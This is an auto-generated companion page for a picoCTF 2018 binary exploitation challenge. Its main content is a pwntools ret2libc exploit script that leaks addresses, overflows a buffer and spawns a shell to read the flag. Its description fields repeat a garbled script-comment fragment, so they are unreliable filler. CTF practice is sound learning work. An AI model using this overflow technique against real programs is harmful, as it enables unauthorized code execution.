# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5CB4D5D8E1CB23D5`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Binary Exploitation/got-2-learn-libc/solution/solve.py
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/got-2-learn-libc/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/python Set contexts Load libraries

## Concept

!/usr/bin/python Set contexts Load libraries

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/python Set contexts Load libraries

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/python
from pwn import *
import os.path

USER = 'Platy' # Change username accordingly.

s = ssh(host='2018shell1.picoctf.com', user=USER) # Make sure ssh-keyz challenge is done first

if not os.path.isfile('./libc.so.6'):
	s.get('/lib32/libc.so.6')

# Set contexts
context(arch='i386', os='linux')

# Load libraries
libc = ELF("./libc.so.6")

libc_read_addr = libc.symbols['read']
libc_system_addr = libc.symbols['system']
libc_exit_addr = libc.symbols['exit']

py = s.run("cd /problems/got-2-learn-libc_3_6e9881e9ff61c814aafaf92921e88e33; ./vuln")
py.recvuntil('\n\n')

py.recvuntil(': ')
puts_addr = int(py.readline(), 16)

py.readuntil(' ')
fflush_addr = int(py.readline(), 16)

py.readuntil(': ')
read_addr = int(py.readline(), 16)

py.readuntil(': ')
write_addr = int(py.readline(), 16)

py.readuntil(': ')
binsh_addr = int(py.readline(), 16)
log.info("/bin/sh: {}".format(hex(binsh_addr))) 

# Calculate offset
libc_offset = read_addr - libc_read_addr

# Calculate libc offsets
system_addr = libc_system_addr + libc_offset
log.info("SYSTEM: {}".format(hex(system_addr))) 
exit_addr = libc_exit_addr + libc_offset
log.info("EXIT: {}".format(hex(exit_addr)))

# Build payload
padding = "A" * 160
exploit = padding + p32(system_addr) + p32(exit_addr) + p32(binsh_addr)

py.sendline(exploit)
py.sendline('echo; cat flag.txt; echo')
py.interactive()

# Close process
py.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Binary Exploitation/got-2-learn-libc/solution/solve.py`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/got-2-learn-libc/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
